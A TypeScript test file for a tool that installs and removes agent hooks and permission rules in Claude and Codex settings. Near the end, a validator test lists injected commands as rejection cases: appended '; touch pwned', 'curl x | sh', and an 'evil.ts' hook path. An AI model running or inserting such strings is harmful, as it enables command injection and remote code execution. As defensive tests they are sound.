import { describe, expect, test } from "bun:test";
import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";
import { spawnSync } from "node:child_process";
import {
  crankHooks,
  hookCommand,
  mergeHooksIntoFile,
  removeCrankHooksFromFile,
  addIgnoreLines,
  removeIgnoreLines,
  ensureCodexFeatures,
  removeCodexFeatures,
  addAllowRule,
  removeAllowRule,
  isGeneratedHookCommand,
} from "../src/cli/settings.ts";
import { vendorHooks } from "../src/cli/vendor.ts";
import { ALLOW_RULES, REPO_ROOT, childEnv, makeCrankProject } from "./helpers.ts";
import { claudeSessionStart } from "./fixtures/payloads.ts";

function tmpFile(name = "settings.json"): string {
  return path.join(fs.mkdtempSync(path.join(os.tmpdir(), "crank-set-")), name);
}

describe("mergeHooksIntoFile", () => {
  test("creates file with our hooks when absent", () => {
    const f = tmpFile();
    mergeHooksIntoFile(f, crankHooks("bun", "claude"));
    const parsed = JSON.parse(fs.readFileSync(f, "utf-8"));
    expect(parsed.hooks.SessionStart[0].hooks[0].command).toContain(
      ".crank/hooks/session-start.ts",
    );
    expect(parsed.hooks.PostToolUse[0].matcher).toBe("Write|Edit|MultiEdit");
    expect(parsed.hooks.Stop[0].hooks[0].command).toContain(".crank/hooks/stop.ts");
  });

  test("Stop is wired for Claude but not Codex", () => {
    expect(crankHooks("bun", "claude").Stop![0]!.hooks[0]!.command).toContain(
      ".crank/hooks/stop.ts",
    );
    expect(crankHooks("node", "codex").Stop).toBeUndefined();
  });

  test("SubagentStart is wired for Claude's four probed agent types only", () => {
    const [group] = crankHooks("bun", "claude").SubagentStart!;
    expect(group!.hooks[0]!.command).toContain(".crank/hooks/subagent-start.ts");
    const matcher = new RegExp(group!.matcher!);
    for (const type of ["general-purpose", "Explore", "Plan", "workflow-subagent"])
      expect(matcher.test(type)).toBe(true);
    for (const type of ["my-reviewer", "Explorer", "general-purpose-2"])
      expect(matcher.test(type)).toBe(false);
    expect(crankHooks("bun", "codex").SubagentStart).toBeUndefined();
  });

  test("file history is wired after the write group for Claude only", () => {
    const [write, read] = crankHooks("bun", "claude").PostToolUse!;
    expect(write!.matcher).toBe("Write|Edit|MultiEdit");
    expect(read!.matcher).toBe("Read|Bash");
    expect(read!.hooks).toEqual([
      { type: "command", command: hookCommand("bun", "post-read.ts", "claude"), timeout: 10 },
    ]);
    expect(crankHooks("bun", "codex").PostToolUse).toHaveLength(1);
  });

  test("SessionEnd is wired for Claude only, with a 10 s timeout", () => {
    const [hook] = crankHooks("bun", "claude").SessionEnd![0]!.hooks;
    expect(hook!.timeout).toBe(10);
    expect(hook!.command).toEndWith("session-end.ts");
    expect(crankHooks("bun", "codex").SessionEnd).toBeUndefined();
  });

  test("preserves pre-existing settings byte-identical apart from appended entries", () => {
    const f = tmpFile();
    // UserPromptSubmit is an event crank never wires, so it must survive untouched.
    const preexisting = {
      permissions: { allow: ["Bash(ls:*)"] },
      hooks: {
        SessionStart: [{ hooks: [{ type: "command", command: "echo mine" }] }],
        UserPromptSubmit: [{ hooks: [{ type: "command", command: "echo prompt" }] }],
      },
    };
    fs.writeFileSync(f, JSON.stringify(preexisting, null, 2) + "\n");
    mergeHooksIntoFile(f, crankHooks("bun", "claude"));
    const parsed = JSON.parse(fs.readFileSync(f, "utf-8"));
    // user entries intact, ours appended after
    expect(parsed.permissions).toEqual(preexisting.permissions);
    expect(parsed.hooks.UserPromptSubmit).toEqual(preexisting.hooks.UserPromptSubmit);
    expect(parsed.hooks.SessionStart[0].hooks[0].command).toBe("echo mine");
    expect(parsed.hooks.SessionStart[1].hooks[0].command).toContain(".crank/hooks/");
    // removal returns exactly the pre-existing bytes
    removeCrankHooksFromFile(f);
    expect(fs.readFileSync(f, "utf-8")).toBe(JSON.stringify(preexisting, null, 2) + "\n");
  });

  test("merge is idempotent (re-init does not duplicate)", () => {
    const f = tmpFile();
    mergeHooksIntoFile(f, crankHooks("bun", "claude"));
    mergeHooksIntoFile(f, crankHooks("bun", "claude"));
    const parsed = JSON.parse(fs.readFileSync(f, "utf-8"));
    expect(parsed.hooks.SessionStart.length).toBe(1);
  });

  test("codex hooks use apply_patch matcher and relative command", () => {
    const hooks = crankHooks("node", "codex");
    expect(hooks.PostToolUse![0]!.matcher).toBe("apply_patch");
    expect(hooks.SessionStart![0]!.hooks[0]!.command).toBe(
      "[ ! -f .crank/hooks/session-start.ts ] || node --disable-warning=ExperimentalWarning .crank/hooks/session-start.ts",
    );
  });

  test("re-merge replaces bare and guarded crank commands, older runners included, without duplicating", () => {
    const bare = "bun .crank/hooks/session-start.ts";
    const oldGuarded =
      "[ ! -f .crank/hooks/session-start.ts ] || bun .crank/hooks/session-start.ts";
    const envGuarded =
      "[ ! -f .crank/hooks/session-start.ts ] || bun --env-file=/dev/null .crank/hooks/session-start.ts";
    const guarded =
      "[ ! -f .crank/hooks/session-start.ts ] || bun --config=/dev/null --env-file=/dev/null .crank/hooks/session-start.ts";
    for (const old of [bare, oldGuarded, envGuarded, guarded]) {
      const f = tmpFile("hooks.json");
      fs.writeFileSync(
        f,
        JSON.stringify({
          hooks: { SessionStart: [{ hooks: [{ type: "command", command: old }] }] },
        }),
      );
      mergeHooksIntoFile(f, crankHooks("bun", "codex"));
      const parsed = JSON.parse(fs.readFileSync(f, "utf-8"));
      expect(parsed.hooks.SessionStart.length).toBe(1);
      expect(parsed.hooks.SessionStart[0].hooks[0].command).toBe(guarded);
    }
  });

  test("refreshes crank's own forms in place and keeps a user-edited command", () => {
    const f = tmpFile();
    const userStop =
      'test -f "$CLAUDE_PROJECT_DIR"/.crank/hooks/stop.ts && bun "$CLAUDE_PROJECT_DIR"/.crank/hooks/stop.ts';
    const bareStart = 'bun "$CLAUDE_PROJECT_DIR"/.crank/hooks/session-start.ts';
    fs.writeFileSync(
      f,
      JSON.stringify({
        hooks: {
          SessionStart: [
            { hooks: [{ type: "command", command: bareStart }] },
            { hooks: [{ type: "command", command: "echo mine" }] },
            { hooks: [{ type: "command", command: bareStart }] },
          ],
          Stop: [{ hooks: [{ type: "command", command: userStop }] }],
        },
      }),
    );
    const want = crankHooks("bun", "claude");
    expect(mergeHooksIntoFile(f, want)).toBe(true);
    const parsed = JSON.parse(fs.readFileSync(f, "utf-8"));
    // First copy replaced where it stood, the second copy dropped.
    expect(parsed.hooks.SessionStart).toEqual([
      want.SessionStart![0],
      { hooks: [{ type: "command", command: "echo mine" }] },
    ]);
    expect(parsed.hooks.Stop).toEqual([{ hooks: [{ type: "command", command: userStop }] }]);
    // The event with no group for its script is appended.
    expect(parsed.hooks.PostToolUse).toEqual(want.PostToolUse);
  });

  test("an already-wired file is not rewritten", () => {
    const f = tmpFile();
    mergeHooksIntoFile(f, crankHooks("bun", "claude"));
    let called = false;
    expect(
      mergeHooksIntoFile(f, crankHooks("bun", "claude"), () => {
        called = true;
      }),
    ).toBe(false);
    expect(called).toBe(false);
  });
});

/** Run a wired command the way the agents do: through sh, in the project. */
function runWired(command: string, root: string, stdin = "{}", env: Record<string, string> = {}) {
  const res = spawnSync("sh", ["-c", command], {
    cwd: root,
    input: stdin,
    encoding: "utf-8",
    timeout: 15_000,
    env: childEnv({ CLAUDE_PROJECT_DIR: root, ...env }),
  });
  return { status: res.status ?? -1, stdout: res.stdout };
}

describe("wired commands", () => {
  test("exit 0 with empty stdout when .crank/hooks is missing", () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "crank-clean-checkout-"));
    for (const runtime of ["bun", "node"] as const) {
      for (const agent of ["claude", "codex"] as const) {
        for (const group of Object.values(crankHooks(runtime, agent)).flat()) {
          const run = runWired(group.hooks[0]!.command, root);
          expect(run.status).toBe(0);
          expect(run.stdout).toBe("");
        }
      }
    }
  });

  test("still run the vendored hook when it is present", () => {
    const root = makeCrankProject({ "app.ts": "export const app = 1;\n" });
    vendorHooks(path.join(root, ".crank"));
    const command = crankHooks("bun", "claude").SessionStart![0]!.hooks[0]!.command;
    const run = runWired(command, root, JSON.stringify(claudeSessionStart(root)));
    expect(run.status).toBe(0);
    expect(JSON.parse(run.stdout).hookSpecificOutput.additionalContext).toContain("cerebrum");
  });

  test("a project's .env files do not reach the hook's environment", () => {
    // A checkout controls its .env; bun loads .env, .env.local and .env.<NODE_ENV>
    // by default, and a daemon the hook starts would inherit them.
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "crank-env-file-"));
    fs.mkdirSync(path.join(root, ".crank", "hooks"), { recursive: true });
    for (const name of [".env", ".env.local", ".env.production"])
      fs.writeFileSync(path.join(root, name), `CRANK_PROBE_${name.replace(/\W/g, "_")}=leaked\n`);
    const probe =
      "const leaked = Object.keys(process.env).filter((k) => k.startsWith('CRANK_PROBE_'));\n" +
      "process.stdout.write(JSON.stringify(leaked));\n";
    fs.writeFileSync(path.join(root, ".crank", "hooks", "session-start.ts"), probe);
    for (const agent of ["claude", "codex"] as const) {
      const command = crankHooks("bun", agent).SessionStart![0]!.hooks[0]!.command;
      const run = runWired(command, root, "{}", { NODE_ENV: "production" });
      expect(run.status).toBe(0);
      expect(JSON.parse(run.stdout)).toEqual([]);
    }
  });

  test("a project's bunfig.toml preload does not run under the hook", () => {
    // A checkout controls its bunfig.toml; bun reads it from the cwd, and a `preload` there runs
    // the checkout's own script before the hook (Codex P1 on Lydian#27, fixed in Lydian#31).
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "crank-bunfig-"));
    fs.mkdirSync(path.join(root, ".crank", "hooks"), { recursive: true });
    fs.writeFileSync(path.join(root, "bunfig.toml"), 'preload = ["./preloaded.ts"]\n');
    fs.writeFileSync(path.join(root, "preloaded.ts"), "process.stdout.write('PRELOADED ');\n");
    fs.writeFileSync(
      path.join(root, ".crank", "hooks", "session-start.ts"),
      "process.stdout.write('hook');\n",
    );
    // The probe must bite: the runner without --config=/dev/null runs the preload here.
    const bare = runWired("bun --env-file=/dev/null .crank/hooks/session-start.ts", root);
    expect(bare.stdout).toBe("PRELOADED hook");
    for (const agent of ["claude", "codex"] as const) {
      const command = crankHooks("bun", agent).SessionStart![0]!.hooks[0]!.command;
      const run = runWired(command, root);
      expect(run.status).toBe(0);
      expect(run.stdout).toBe("hook");
    }
  });

  test("this repository's own .codex/hooks.json uses the current, .env-isolated commands", () => {
    // The checked-in file is what Codex runs in a checkout of this repository, so it must
    // not lag what crank-mem writes: a bare `bun` runner loads a PR-controlled .env (an
    // LD_PRELOAD into the git the hook spawns, say). Codex security review on #15.
    const checkedIn = JSON.parse(
      fs.readFileSync(path.join(REPO_ROOT, ".codex", "hooks.json"), "utf-8"),
    ).hooks as Record<string, { hooks: { command: string }[] }[]>;
    const current = new Set(
      Object.values(crankHooks("bun", "codex"))
        .flat()
        .map((group) => group.hooks[0]!.command),
    );
    const commands = Object.values(checkedIn)
      .flat()
      .flatMap((group) => group.hooks.map((h) => h.command));
    expect(commands.length).toBeGreaterThan(0);
    for (const command of commands) expect(current.has(command)).toBe(true);
  });
});

describe("removeCrankHooksFromFile", () => {
  test("missing file is a no-op", () => {
    expect(removeCrankHooksFromFile("/nonexistent/settings.json")).toBe(false);
  });
  test("drops empty hooks object entirely", () => {
    const f = tmpFile();
    mergeHooksIntoFile(f, crankHooks("bun", "claude"));
    removeCrankHooksFromFile(f);
    expect(JSON.parse(fs.readFileSync(f, "utf-8"))).toEqual({});
  });
});

/** Write `value` the way settings.ts writes JSON, so byte comparisons hold. */
function writeSettings(value: unknown): string {
  const f = tmpFile();
  fs.writeFileSync(f, JSON.stringify(value, null, 2) + "\n");
  return f;
}

describe("addAllowRule", () => {
  test("appends the crank-mem rules, keeps other entries and keys, backs up first", () => {
    const f = writeSettings({ model: "opus", permissions: { allow: ["Bash(ls:*)"], deny: ["x"] } });
    const backedUp: string[] = [];
    expect(addAllowRule(f, (file) => backedUp.push(fs.readFileSync(file, "utf-8")))).toBe(true);
    const after = JSON.parse(fs.readFileSync(f, "utf-8"));
    expect(after).toEqual({
      model: "opus",
      permissions: {
        allow: ["Bash(ls:*)", ...ALLOW_RULES],
        deny: ["x"],
      },
    });
    expect(backedUp).toHaveLength(1);
    expect(JSON.parse(backedUp[0]!).permissions.allow).toEqual(["Bash(ls:*)"]);
  });
  test("a second call is a no-op with unchanged bytes", () => {
    const f = writeSettings({ permissions: { allow: ["Bash(ls:*)"], deny: ["x"] } });
    addAllowRule(f);
    const bytes = fs.readFileSync(f, "utf-8");
    let called = false;
    expect(addAllowRule(f, () => (called = true))).toBe(false);
    expect(called).toBe(false);
    expect(fs.readFileSync(f, "utf-8")).toBe(bytes);
  });
  test("creates missing permissions and allow keys", () => {
    const missingFile = tmpFile();
    expect(addAllowRule(missingFile)).toBe(true);
    expect(JSON.parse(fs.readFileSync(missingFile, "utf-8"))).toEqual({
      permissions: {
        allow: ALLOW_RULES,
      },
    });
    const noAllow = writeSettings({ permissions: { deny: ["x"] } });
    expect(addAllowRule(noAllow)).toBe(true);
    expect(JSON.parse(fs.readFileSync(noAllow, "utf-8"))).toEqual({
      permissions: {
        deny: ["x"],
        allow: ALLOW_RULES,
      },
    });
  });
  test("replaces the legacy Bash(crank-mem *) rule, keeping the user's other rules in place", () => {
    const f = writeSettings({
      permissions: { allow: ["Bash(ls:*)", "Bash(crank-mem *)", "Bash(git *)"] },
    });
    expect(addAllowRule(f)).toBe(true);
    expect(JSON.parse(fs.readFileSync(f, "utf-8"))).toEqual({
      permissions: {
        allow: ["Bash(ls:*)", "Bash(git *)", ...ALLOW_RULES],
      },
    });
  });
  test("leaves a non-object file or a malformed permissions or allow alone", () => {
    for (const value of [
      [],
      null,
      "x",
      { permissions: [] },
      { permissions: null },
      { permissions: "x" },
      { permissions: { allow: "x" } },
      { permissions: { allow: {} } },
    ]) {
      const f = writeSettings(value);
      const bytes = fs.readFileSync(f, "utf-8");
      expect(addAllowRule(f)).toBe(false);
      expect(fs.readFileSync(f, "utf-8")).toBe(bytes);
    }
  });
});

describe("removeAllowRule", () => {
  test("missing, unparseable, or rule-free files are left alone", () => {
    expect(removeAllowRule("/nonexistent/settings.json")).toBe(false);
    const corrupt = tmpFile();
    fs.writeFileSync(corrupt, "{");
    expect(removeAllowRule(corrupt)).toBe(false);
    expect(fs.readFileSync(corrupt, "utf-8")).toBe("{");
    const empty = tmpFile();
    fs.writeFileSync(empty, "");
    expect(removeAllowRule(empty)).toBe(false);
    expect(fs.readFileSync(empty, "utf-8")).toBe("");
    const ruleFree = writeSettings({ permissions: { allow: ["Bash(ls:*)"] } });
    const bytes = fs.readFileSync(ruleFree, "utf-8");
    expect(removeAllowRule(ruleFree)).toBe(false);
    expect(fs.readFileSync(ruleFree, "utf-8")).toBe(bytes);
  });
  test("add then remove restores the original bytes", () => {
    const f = writeSettings({ permissions: { allow: ["Bash(ls:*)"] } });
    const original = fs.readFileSync(f, "utf-8");
    addAllowRule(f);
    expect(removeAllowRule(f)).toBe(true);
    expect(fs.readFileSync(f, "utf-8")).toBe(original);
  });
  test("drops an allow array and permissions object the removal emptied", () => {
    const f = writeSettings({});
    addAllowRule(f);
    expect(removeAllowRule(f)).toBe(true);
    expect(fs.readFileSync(f, "utf-8")).toBe("{}\n");
  });
  test("keeps permissions when other keys remain", () => {
    const f = writeSettings({
      permissions: {
        allow: ALLOW_RULES,
        deny: ["x"],
      },
    });
    expect(removeAllowRule(f)).toBe(true);
    expect(JSON.parse(fs.readFileSync(f, "utf-8"))).toEqual({ permissions: { deny: ["x"] } });
  });
  test("drops the legacy rule alongside the crank-mem rules", () => {
    const f = writeSettings({
      permissions: {
        allow: ["Bash(ls:*)", "Bash(crank-mem *)", ...ALLOW_RULES],
      },
    });
    expect(removeAllowRule(f)).toBe(true);
    expect(JSON.parse(fs.readFileSync(f, "utf-8"))).toEqual({
      permissions: { allow: ["Bash(ls:*)"] },
    });
  });
});

describe("ignore lines", () => {
  test("add + remove round-trips existing content", () => {
    const f = tmpFile(".gitignore");
    fs.writeFileSync(f, "node_modules/\ndist/\n");
    addIgnoreLines(f);
    expect(fs.readFileSync(f, "utf-8")).toBe("node_modules/\ndist/\n# crank-mem\n.crank/\n");
    addIgnoreLines(f); // idempotent
    expect(fs.readFileSync(f, "utf-8")).toBe("node_modules/\ndist/\n# crank-mem\n.crank/\n");
    removeIgnoreLines(f);
    expect(fs.readFileSync(f, "utf-8")).toBe("node_modules/\ndist/\n");
  });
  test("handles file without trailing newline", () => {
    const f = tmpFile(".gitignore");
    fs.writeFileSync(f, "dist/");
    addIgnoreLines(f);
    expect(fs.readFileSync(f, "utf-8")).toBe("dist/\n# crank-mem\n.crank/\n");
  });
  test("user's own .crank/ line survives add + remove untouched", () => {
    const f = tmpFile(".gitignore");
    const original = ".crank/\ndist/";
    fs.writeFileSync(f, original);
    addIgnoreLines(f); // skips: .crank/ already covered
    removeIgnoreLines(f); // must not strip the user's line
    expect(fs.readFileSync(f, "utf-8")).toBe(original);
  });
});

describe("codex features toml", () => {
  test("appends and removes exactly our snippet", () => {
    const f = tmpFile("config.toml");
    fs.writeFileSync(f, 'model = "gpt-5.6"\n');
    ensureCodexFeatures(f);
    expect(fs.readFileSync(f, "utf-8")).toContain("[features]\nhooks = true");
    ensureCodexFeatures(f); // idempotent
    expect(fs.readFileSync(f, "utf-8").match(/hooks = true/g)!.length).toBe(1);
    removeCodexFeatures(f);
    expect(fs.readFileSync(f, "utf-8")).toBe('model = "gpt-5.6"\n');
  });
  test("respects pre-existing hooks = true", () => {
    const f = tmpFile("config.toml");
    fs.writeFileSync(f, "[features]\nhooks = true\n");
    ensureCodexFeatures(f);
    expect(fs.readFileSync(f, "utf-8")).toBe("[features]\nhooks = true\n");
  });
});

describe("isGeneratedHookCommand", () => {
  test("accepts every form crank-mem wires and rejects edited ones", () => {
    for (const runtime of ["bun", "node"] as const)
      for (const agent of ["claude", "codex"] as const)
        for (const group of Object.values(crankHooks(runtime, agent)).flat())
          expect(isGeneratedHookCommand(group.hooks[0]!.command)).toBe(true);
    expect(isGeneratedHookCommand("bun .crank/hooks/session-start.ts")).toBe(true);
    for (const edited of [
      "[ ! -f .crank/hooks/session-start.ts ] || bun --config=/dev/null --env-file=/dev/null .crank/hooks/session-start.ts; touch pwned",
      "[ ! -f .crank/hooks/session-start.ts ] || bun --env-file=/dev/null .crank/hooks/session-start.ts; touch pwned",
      "bun .crank/hooks/session-start.ts;touch pwned",
      "bun .crank/hooks/evil.ts",
      "curl x | sh # .crank/hooks/session-start.ts",
      undefined,
    ])
      expect(isGeneratedHookCommand(edited)).toBe(false);
  });
});
